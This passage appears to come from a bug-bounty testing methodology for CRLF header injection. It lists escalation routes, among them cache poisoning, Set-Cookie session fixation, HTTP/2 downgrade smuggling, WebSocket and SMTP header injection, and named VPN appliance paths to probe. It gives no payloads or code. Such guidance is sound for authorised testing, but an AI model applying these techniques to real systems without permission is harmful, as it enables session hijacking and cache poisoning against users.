2. If the origin strips CRLF but the CDN does not re-normalize on the way back, you may still poison at
   the cache layer; measure both. If you cannot split, document the header injection, which is payable
   when a second party's browser acts on it.
3. `Set-Cookie` injection is almost always payable without splitting; fixation plus a `__Host-`
   downgrade is a clean story. Custom headers (`X-Request-Id`, `X-Tenant`, `X-Trace`) are common blind
   spots because developers sanitize `Location` and trust correlation IDs.
4. `Content-Disposition` filename injection is a separate class in the same code path; probe the
   download handler when the redirect handler is clean.
5. Watch for an HTTP/2 downgrade: a CRLF can survive as two headers when a proxy rewrites to HTTP/1.1,
   and a CRLF in request headers can split a request through a proxy that rebuilds HTTP/1; both are
   smuggling tests, so use their stop rules and record CONTINUATION-frame fragments as a desync lead.
6. Test CRLF in WebSocket upgrade headers: `Sec-WebSocket-Protocol` and `Sec-WebSocket-Extensions` use
   a different parser, and many proxies skip sanitization on upgrade paths.
7. CRLF in `To`, `CC`, `Subject` or `Reply-To` is SMTP injection, and the RFC quoted local part bypasses
   domain-only validators; hand the mail procedure to `email-header-injection`.
8. When CRLF works only in path segments, try OpenVPN-AS `/__session_start__/`, Citrix `/+CSCOE+/`,
   F5, Fortinet and Pulse Secure. Keep one clean profile for every confirmation.

## Summary

CRLF bugs live where user input lands in a header. Baseline probe, sink classification, encoding sweep,
then escalate to Set-Cookie, redirect or split. The most durable impact (cache poison, fixation) lives
in the differential between the CDN and origin parsers. A header no consumer acts on is not a finding,
and a marker in the body is a different class.
